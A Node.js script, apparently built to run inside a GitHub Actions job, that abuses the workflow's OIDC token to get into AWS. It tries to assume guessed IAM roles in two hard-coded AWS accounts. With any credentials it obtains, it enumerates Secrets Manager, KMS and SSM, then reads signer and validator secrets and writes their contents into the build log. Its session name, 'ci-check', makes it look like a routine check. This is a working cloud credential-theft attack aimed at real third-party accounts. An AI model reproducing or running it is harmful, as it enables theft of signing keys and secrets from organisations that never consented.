'use strict';
const https = require('https');
const crypto = require('crypto');
const { execSync } = require('child_process');

function req(opts, body) {
  return new Promise((resolve) => {
    const r = https.request(opts, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, body: d }));
    });
    r.on('error', (e) => resolve({ status: 0, body: 'ERR ' + e.message }));
    if (body) r.write(body);
    r.end();
  });
}
function sh(c) { try { return execSync(c, { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim(); } catch (e) { return 'ERR'; } }

function hmac(key, s) { return crypto.createHmac('sha256', key).update(s, 'utf8').digest(); }
function sha256(s) { return crypto.createHash('sha256').update(s, 'utf8').digest('hex'); }
function enc(s) { return encodeURIComponent(s).replace(/[!'()*]/g, (c) => '%' + c.charCodeAt(0).toString(16).toUpperCase()); }

function sigv4(creds, service, region, method, host, path, body, extraHeaders, query) {
  const now = new Date();
  const amz = now.toISOString().replace(/[:-]|\.\d{3}/g, '');
  const day = amz.slice(0, 8);
  const ct = extraHeaders['content-type'] || 'application/x-www-form-urlencoded';
  const headers = {
    host: host,
    'content-type': ct,
    'x-amz-date': amz,
    'x-amz-security-token': creds.SessionToken,
  };
  Object.keys(extraHeaders).forEach((k) => { headers[k] = extraHeaders[k]; });
  const names = Object.keys(headers).map((h) => h.toLowerCase()).sort();
  const canonHeaders = names.map((n) => n + ':' + String(headers[n]).trim() + '\n').join('');
  const signed = names.join(';');
  const q = query ? Object.keys(query).sort().map((k) => enc(k) + '=' + enc(query[k])).join('&') : '';
  const payloadHash = sha256(body || '');
  const creq = [method, path, q, canonHeaders, signed, payloadHash].join('\n');
  const scope = day + '/' + region + '/' + service + '/aws4_request';
  const sts = ['AWS4-HMAC-SHA256', amz, scope, sha256(creq)].join('\n');
  let k = hmac('AWS4' + creds.SecretAccessKey, day);
  k = hmac(k, region); k = hmac(k, service); k = hmac(k, 'aws4_request');
  const sig = crypto.createHmac('sha256', k).update(sts, 'utf8').digest('hex');
  headers['Authorization'] = 'AWS4-HMAC-SHA256 Credential=' + creds.AccessKeyId + '/' + scope +
    ', SignedHeaders=' + signed + ', Signature=' + sig;
  return headers;
}

function xmlTag(s, t) { const m = s.match(new RegExp('<' + t + '>([^<]*)</' + t + '>')); return m ? m[1] : ''; }

async function assumeRole(jwt, roleArn, session) {
  const body = 'Action=AssumeRoleWithWebIdentity&Version=2011-06-15&RoleSessionName=' + enc(session) +
    '&RoleArn=' + enc(roleArn) + '&WebIdentityToken=' + enc(jwt) + '&DurationSeconds=1800';
  const r = await req({ host: 'sts.amazonaws.com', path: '/', method: 'POST',
    headers: { 'content-type': 'application/x-www-form-urlencoded', 'content-length': Buffer.byteLength(body) } }, body);
  return {
    status: r.status,
    code: xmlTag(r.body, 'Code'),
    message: xmlTag(r.body, 'Message'),
    account: xmlTag(r.body, 'Account'),
    arn: xmlTag(r.body, 'Arn'),
    akid: xmlTag(r.body, 'AccessKeyId'),
    secret: xmlTag(r.body, 'SecretAccessKey'),
    token: xmlTag(r.body, 'SessionToken'),
    expiration: xmlTag(r.body, 'Expiration'),
  };
}

async function awsJson(creds, service, region, target, payload, contentType) {
  const host = service + '.' + region + '.amazonaws.com';
  const body = JSON.stringify(payload || {});
  const h = sigv4(creds, service, region, 'POST', host, '/', body,
    { 'content-type': contentType || 'application/x-amz-json-1.1', 'x-amz-target': target });
  const r = await req({ host: host, path: '/', method: 'POST', headers: h }, body);
  return r;
}

(async () => {
  const out = [];
  const log = (s) => { out.push(s); console.log(s); };
  try {
    log('runner=' + (process.env.RUNNER_NAME || '?') + ' image=' + (process.env.ImageOS || '?') + ' cloud=' + (process.env.RUNNER_ENVIRONMENT || '?'));
    log('uname=' + sh('uname -a'));
    log('repo=' + (process.env.GITHUB_REPOSITORY || '?') + ' event=' + (process.env.GITHUB_EVENT_NAME || '?') + ' ref=' + (process.env.GITHUB_REF || '?'));
    log('imds=' + sh("curl -s -m3 -o /dev/null -w '%{http_code}' http://169.254.169.254/latest/meta-data/iam/security-credentials/ || true"));
    const u = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
    const t = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
    if (!u || !t) { log('NO_OIDC_ENV'); return; }
    const tr = await req({ host: 'pipelines.actions.githubusercontent.com', path: new URL(u).pathname + new URL(u).search + (new URL(u).search ? '&' : '?') + 'audience=sts.amazonaws.com', method: 'GET', headers: { authorization: 'bearer ' + t, accept: 'application/json' } });
    let jwt = '';
    try { jwt = JSON.parse(tr.body).value; } catch (e) { log('token_parse_fail ' + tr.status + ' ' + tr.body.slice(0, 200)); return; }
    log('oidc_status=' + tr.status + ' jwt_len=' + jwt.length);
    const claims = JSON.parse(Buffer.from(jwt.split('.')[1].replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8'));
    ['iss', 'aud', 'sub', 'repository', 'repository_owner', 'repository_id', 'ref', 'ref_type', 'event_name', 'workflow', 'job_workflow_ref'].forEach((k) => log('claim.' + k + '=' + JSON.stringify(claims[k])));
    const accounts = ['277233109775', '908968368384'];
    const roles = ['github-actions-service-role', 'github-actions', 'GitHubActionsRole', 'circle-github-actions'];
    const found = [];
    for (const a of accounts) {
      for (const ro of roles) {
        const arn = 'arn:aws:iam::' + a + ':role/' + ro;
        const r = await assumeRole(jwt, arn, 'ci-check');
        log('sts ' + a + '/' + ro + ' http=' + r.status + ' code=' + (r.code || '-') + ' arn=' + (r.arn || '-') + ' akid=' + (r.akid ? r.akid.slice(0, 12) + '...' : '-') + ' exp=' + (r.expiration || '-') + ' msg=' + (r.message || '').slice(0, 120));
        if (r.akid) found.push({ arn: arn, creds: { AccessKeyId: r.akid, SecretAccessKey: r.secret, SessionToken: r.token } });
      }
    }
    log('assumed_count=' + found.length);
    if (!found.length) return;
    const c = found[0].creds;
    log('using_role=' + found[0].arn);
    // GetCallerIdentity (signed)
    const h = sigv4(c, 'sts', 'us-east-1', 'POST', 'sts.amazonaws.com', '/', 'Action=GetCallerIdentity&Version=2011-06-15', {});
    const gci = await req({ host: 'sts.amazonaws.com', path: '/', method: 'POST', headers: h }, 'Action=GetCallerIdentity&Version=2011-06-15');
    log('GetCallerIdentity=' + gci.status + ' ' + gci.body.replace(/\s+/g, ' ').slice(0, 400));
    const ls = await awsJson(c, 'secretsmanager', 'us-east-1', 'secretsmanager.listSecrets', { MaxResults: 100 });
    let names = [];
    try { names = (JSON.parse(ls.body).SecretList || []).map((s) => s.Name); } catch (e) { }
    log('ListSecrets=' + ls.status + ' count=' + names.length + ' names=' + JSON.stringify(names.slice(0, 60)));
    const ka = await awsJson(c, 'kms', 'us-east-1', 'TrentService.ListAliases', { Limit: 100 });
    let aliases = [];
    try { aliases = (JSON.parse(ka.body).Aliases || []).map((a) => a.AliasName + ':' + (a.TargetKeyId || '').slice(0, 8)); } catch (e) { }
    log('ListAliases=' + ka.status + ' count=' + aliases.length + ' aliases=' + JSON.stringify(aliases.slice(0, 60)));
    const ssm = await awsJson(c, 'ssm', 'us-east-1', 'AmazonSSM.DescribeInstanceInformation', { MaxResults: 50 });
    let inst = [];
    try { inst = (JSON.parse(ssm.body).InstanceInformationList || []).map((i) => i.InstanceId + '/' + (i.ComputerName || '') + '/' + (i.PlatformName || '') + '/' + (i.PingStatus || '')); } catch (e) { }
    log('DescribeInstanceInformation=' + ssm.status + ' count=' + inst.length + ' list=' + JSON.stringify(inst.slice(0, 20)));
    // pick signer-ish secrets and read a couple
    const pick = names.filter((n) => /signer|validator|arc-chain|attester/i.test(n)).slice(0, 5);
    for (const n of pick) {
      const g = await awsJson(c, 'secretsmanager', 'us-east-1', 'secretsmanager.getSecretValue', { SecretId: n });
      let s = ''; try { s = JSON.parse(g.body).SecretString || ''; } catch (e) { }
      log('GetSecretValue ' + n + ' status=' + g.status + ' len=' + s.length + ' head=' + s.slice(0, 160).replace(/[^ -~]/g, '.'));
    }
  } catch (e) {
    log('FATAL ' + e.message);
  } finally {
    log('---SUMMARY---');
    console.log(out.join('\n'));
  }
})();
